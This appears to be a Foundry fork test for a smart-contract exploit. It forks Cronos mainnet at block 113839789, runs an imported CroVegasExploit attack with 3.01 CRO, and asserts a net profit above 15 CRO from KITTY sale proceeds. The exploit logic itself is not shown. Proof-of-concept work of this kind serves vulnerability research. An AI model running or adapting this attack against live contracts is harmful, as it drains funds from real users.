// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "../src/CroVegasExploit.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address account, uint256 newBalance) external;
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}

/// @notice Dry-run proof against deployed Cronos state at pinned block 113839789.
contract EX160ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    receive() external payable {}

    function testAttackOnPinnedFork() public {
        string memory rpc = vm.envOr("RPC_URL", string("https://evm.cronos.org"));
        vm.createSelectFork(rpc, 113839789);
        vm.deal(address(this), 5 ether);

        uint256 startBal = address(this).balance;
        CroVegasExploit exploit = new CroVegasExploit();
        exploit.attack{value: 3.01 ether}();

        uint256 endBal = address(this).balance;
        // Contract forwards the KITTY sale proceeds (~18.55 CRO); 3.01 CRO was spent inside attack().
        require(endBal > startBal + 15 ether, "expected >15 CRO net profit");
    }
}
